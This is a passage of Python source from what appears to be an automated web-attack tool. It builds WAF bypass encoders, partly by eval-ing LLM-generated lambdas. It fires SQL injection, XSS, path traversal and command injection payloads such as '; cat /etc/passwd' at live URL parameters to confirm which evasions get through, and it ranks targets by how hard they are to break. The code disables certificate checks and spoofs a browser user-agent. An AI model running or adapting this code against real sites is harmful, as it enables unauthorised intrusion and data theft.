        _safe_globals = {'__builtins__': _safe_builtins}
        # Allowed string/list methods
        _allowed_attrs = {
            'replace', 'upper', 'lower', 'encode', 'decode', 'join', 'split',
            'strip', 'lstrip', 'rstrip', 'startswith', 'endswith', 'format',
            'center', 'ljust', 'rjust', 'zfill', 'swapcase', 'title',
        }
        for line in raw.strip().splitlines():
            line = line.strip()
            # Extract lambda from lines like "1. lambda p: ..."
            m = _re.search(r'(lambda\s+\w+\s*:.+)', line)
            if m:
                lambda_str = m.group(1).strip().rstrip(',')
                try:
                    # Safety: reject any dangerous constructs
                    _forbidden = {'import', '__', 'eval', 'exec', 'open', 'os.',
                                  'sys.', 'subprocess', 'compile', 'globals', 'locals',
                                  'getattr', 'setattr', 'delattr', 'breakpoint',
                                  'classmethod', 'staticmethod', 'property',
                                  'type(', 'vars(', 'dir(', 'help('}
                    if any(f in lambda_str for f in _forbidden):
                        continue
                    if len(lambda_str) > 256:
                        continue  # reject suspiciously long expressions
                    # Parse the AST to verify it's actually a lambda with
                    # only safe operations (no calls except str methods)
                    tree = _ast.parse(lambda_str, mode='eval')
                    # Validate: only allow Call nodes on Attribute with safe names
                    safe = True
                    for node in _ast.walk(tree):
                        if isinstance(node, _ast.Attribute):
                            if node.attr not in _allowed_attrs:
                                safe = False
                                break
                    if not safe:
                        continue
                    func = eval(lambda_str, _safe_globals)  # noqa: S307
                    # Verify it's callable and produces different output
                    test_result = func(blocked_payload)
                    if isinstance(test_result, str) and test_result != blocked_payload:
                        encoders.append(func)
                except Exception:
                    continue

        if encoders:
            logger.info(f"[LLM] Generated {len(encoders)} adaptive WAF bypass encoders for {waf_name}")
        return encoders

    def detect_server_tech(self, headers: Dict, body: str = "") -> Dict[str, str]:
        """Detect server technology stack from headers and body content.
        
        Returns dict with detected technology info.
        """
        tech = {}
        
        server = headers.get("Server", headers.get("server", ""))
        powered_by = headers.get("X-Powered-By", headers.get("x-powered-by", ""))
        
        if server:
            tech["server"] = server
            if "nginx" in server.lower():
                tech["web_server"] = "nginx"
            elif "apache" in server.lower():
                tech["web_server"] = "apache"
            elif "microsoft-iis" in server.lower():
                tech["web_server"] = "iis"
            elif "litespeed" in server.lower():
                tech["web_server"] = "litespeed"
        
        if powered_by:
            tech["powered_by"] = powered_by
            if "php" in powered_by.lower():
                tech["language"] = "php"
            elif "asp.net" in powered_by.lower():
                tech["language"] = "asp.net"
            elif "express" in powered_by.lower():
                tech["language"] = "node"
        
        # Check body for more tech indicators
        if body:
            if re.search(r'wp-content|wordpress', body, re.I):
                tech["cms"] = "wordpress"
                tech["language"] = "php"
                tech["likely_db"] = "mysql"
            elif re.search(r'drupal', body, re.I):
                tech["cms"] = "drupal"
                tech["language"] = "php"
            elif re.search(r'joomla', body, re.I):
                tech["cms"] = "joomla"
                tech["language"] = "php"
                tech["likely_db"] = "mysql"
            elif re.search(r'laravel', body, re.I):
                tech["cms"] = "laravel"
                tech["language"] = "php"
            elif re.search(r'django', body, re.I):
                tech["framework"] = "django"
                tech["language"] = "python"
                tech["likely_db"] = "postgresql"
            elif re.search(r'\.aspx|__VIEWSTATE', body, re.I):
                tech["language"] = "asp.net"
                tech["likely_db"] = "mssql"
        
        return tech

    async def batch_detect(self, urls: List[str]) -> List[ProtectionInfo]:
        """Detect protections for multiple URLs concurrently.
        
        Args:
            urls: List of URLs to check
            
        Returns:
            List of ProtectionInfo results
        """
        async with aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=self.timeout),
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            }
        ) as session:
            tasks = [self.detect(url, session) for url in urls]
            results = await asyncio.gather(*tasks, return_exceptions=True)
            
            return [r if isinstance(r, ProtectionInfo) else ProtectionInfo(url=urls[i], risk_level="error")
                    for i, r in enumerate(results)]

    def classify_target(self, info: ProtectionInfo) -> str:
        """Classify a target based on its protections.
        
        Returns:
            'green' (easy), 'yellow' (moderate), 'red' (hard), 'black' (skip)
        """
        if info.risk_level == "extreme":
            return "black"
        if info.risk_level == "high":
            return "red"
        if info.risk_level == "medium":
            return "yellow"
        return "green"

    async def verify_bypass(self, url: str, waf_name: str,
                             session: aiohttp.ClientSession = None) -> dict:
        """v5.0: Actively test WAF bypass encoders against a live target.
        
        Sends a known-blocked payload (SELECT 1), then tries each encoder
        to see which ones pass through the WAF.
        
        Returns dict:
            {
                'waf': str,
                'blocked_payload': str,
                'working_encoders': [int, ...],  # indices into get_bypass_encoders()
                'working_techniques': [str, ...],
                'bypass_confirmed': bool,
            }
        """
        import aiohttp as _aio
        
        result = {
            'waf': waf_name,
            'blocked_payload': None,
            'working_encoders': [],
            'working_techniques': [],
            'bypass_confirmed': False,
        }
        
        _own_session = session is None
        if _own_session:
            session = _aio.ClientSession(
                timeout=_aio.ClientTimeout(total=self.timeout),
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}
            )
        
        try:
            # Step 1: Verify the WAF blocks a known-bad payload
            from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
            parsed = urlparse(url)
            params = parse_qs(parsed.query, keep_blank_values=True)
            if not params:
                return result
            
            # Pick first parameter
            first_param = list(params.keys())[0]
            
            blocked_payload = "' UNION SELECT 1,2,3-- -"
            result['blocked_payload'] = blocked_payload
            
            # Build test URL with blocked payload
            test_params = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}
            test_params[first_param] = str(test_params[first_param]) + blocked_payload
            test_qs = urlencode(test_params)
            test_url = urlunparse(parsed._replace(query=test_qs))
            
            # Send blocked payload
            blocked_status = None
            blocked_body_len = 0
            try:
                async with session.get(test_url, ssl=False, allow_redirects=True) as resp:
                    blocked_status = resp.status
                    blocked_body = await resp.text(errors='ignore')
                    blocked_body_len = len(blocked_body)
            except Exception:
                return result
            
            # If the WAF didn't block it (2xx), the payload already works
            if blocked_status and 200 <= blocked_status < 300:
                result['bypass_confirmed'] = True
                result['working_techniques'].append('direct')
                return result
            
            # Step 2: Try each encoder and see if it gets through
            encoders = self.get_bypass_encoders(waf_name)
            for idx, encoder in enumerate(encoders):
                try:
                    encoded_payload = encoder(blocked_payload)
                    enc_params = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}
                    enc_params[first_param] = str(enc_params[first_param]) + encoded_payload
                    enc_qs = urlencode(enc_params)
                    enc_url = urlunparse(parsed._replace(query=enc_qs))
                    
                    async with session.get(enc_url, ssl=False, allow_redirects=True) as resp:
                        enc_status = resp.status
                        enc_body = await resp.text(errors='ignore')
                    
                    # Bypass confirmed if: status changed from 403/block to 200, 
                    # or body length changed significantly (WAF page vs app page)
                    if (200 <= enc_status < 300 and blocked_status >= 400):
                        result['working_encoders'].append(idx)
                        result['bypass_confirmed'] = True
                        logger.info(f"[WAF] Bypass #{idx} works for {waf_name} on {url[:60]}")
                    elif (enc_status == blocked_status and 
                          abs(len(enc_body) - blocked_body_len) > 100):
                        # Same status but very different body — possible bypass
                        result['working_encoders'].append(idx)
                        result['bypass_confirmed'] = True
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue
            
            # Step 3: Test technique preferences
            techniques = self.get_preferred_techniques(waf_name)
            result['working_techniques'] = techniques
            
        finally:
            if _own_session:
                await session.close()
        
        return result

    # ──────────────────────────────────────────────────────────
    # Rate-limit detection
    # ──────────────────────────────────────────────────────────

    async def detect_rate_limit(
        self, url: str, session: aiohttp.ClientSession = None,
        burst: int = 10, proxy: str = None,
    ) -> Dict:
        """Send a burst of rapid requests to detect rate limiting.
        
        Returns:
            {
                'rate_limited': bool,
                'threshold': int | None,  # request # where block occurred
                'status_code': int | None,
                'retry_after': str | None,
                'headers': dict,  # rate-limit related headers
            }
        """
        result = {
            'rate_limited': False,
            'threshold': None,
            'status_code': None,
            'retry_after': None,
            'headers': {},
        }

        own_session = session is None
        if own_session:
            session = aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=self.timeout),
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
            )

        try:
            for i in range(1, burst + 1):
                try:
                    async with session.get(
                        url, ssl=False, allow_redirects=False, proxy=proxy,
                    ) as resp:
                        status = resp.status
                        hdrs = dict(resp.headers)

                        # Collect rate-limit headers
                        for h in ('X-RateLimit-Limit', 'X-RateLimit-Remaining',
                                  'X-RateLimit-Reset', 'Retry-After',
                                  'RateLimit-Limit', 'RateLimit-Remaining',
                                  'RateLimit-Reset', 'X-Rate-Limit-Limit'):
                            val = hdrs.get(h, hdrs.get(h.lower(), ''))
                            if val:
                                result['headers'][h] = val

                        if status == 429 or status == 503:
                            result['rate_limited'] = True
                            result['threshold'] = i
                            result['status_code'] = status
                            result['retry_after'] = (
                                hdrs.get('Retry-After', hdrs.get('retry-after'))
                            )
                            break
                except Exception as e:
                    logger.debug(f"[WAF] Rate-limit probe #{i} error: {e}")
                    continue

            # Even without 429, presence of rate-limit headers is informational
            if result['headers'] and not result['rate_limited']:
                remaining = result['headers'].get(
                    'X-RateLimit-Remaining',
                    result['headers'].get('RateLimit-Remaining', ''),
                )
                if remaining and remaining.isdigit() and int(remaining) < 10:
                    result['rate_limited'] = True
                    result['threshold'] = burst

        finally:
            if own_session:
                await session.close()

        return result

    # ──────────────────────────────────────────────────────────
    # Active WAF probing
    # ──────────────────────────────────────────────────────────

    async def active_probe(
        self, url: str, session: aiohttp.ClientSession = None,
    ) -> Dict:
        """Actively probe WAF with known-malicious patterns to confirm
        blocking behaviour and identify the blocking response signature.
        
        Returns:
            {
                'waf_active': bool,
                'blocked_patterns': [str, ...],
                'block_status': int | None,
                'block_body_snippet': str,
            }
        """
        result = {
            'waf_active': False,
            'blocked_patterns': [],
            'block_status': None,
            'block_body_snippet': '',
        }

        own_session = session is None
        if own_session:
            session = aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=self.timeout),
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"},
            )

        from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        # If no params, append a synthetic one
        if not params:
            test_base = url + ("&" if "?" in url else "?") + "testparam="
        else:
            test_base = None

        probes = [
            ("sqli", "' OR 1=1-- -"),
            ("xss", "<script>alert(1)</script>"),
            ("traversal", "../../../../etc/passwd"),
            ("rce", "; cat /etc/passwd"),
            ("union", "' UNION SELECT 1,2,3-- -"),
        ]

        # First get a clean baseline
        try:
            async with session.get(url, ssl=False, allow_redirects=True) as resp:
                baseline_status = resp.status
                baseline_len = len(await resp.text(errors='ignore'))
        except Exception:
            if own_session:
                await session.close()
            return result

        try:
            for probe_name, payload in probes:
                try:
                    if test_base:
                        probe_url = test_base + payload
                    else:
                        # Inject into first param
                        first_param = list(params.keys())[0]
                        p = {k: (v[0] if isinstance(v, list) else v) for k, v in params.items()}
                        p[first_param] = str(p[first_param]) + payload
                        probe_url = urlunparse(parsed._replace(query=urlencode(p)))

                    async with session.get(
                        probe_url, ssl=False, allow_redirects=True,
                    ) as resp:
                        status = resp.status
                        body = await resp.text(errors='ignore')

                    # Blocked if: 403 when baseline was 200, or significant body difference
                    if status in (403, 406, 418, 429, 501, 503) and baseline_status == 200:
                        result['waf_active'] = True
                        result['blocked_patterns'].append(probe_name)
                        if not result['block_status']:
                            result['block_status'] = status
                            result['block_body_snippet'] = body[:300]
                    elif (status == baseline_status and
                          abs(len(body) - baseline_len) > baseline_len * 0.5 and
                          baseline_len > 100):
                        # Same status but very different body — WAF injected custom page
                        result['waf_active'] = True
                        result['blocked_patterns'].append(probe_name)

                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue

        finally:
            if own_session:
                await session.close()

        return result
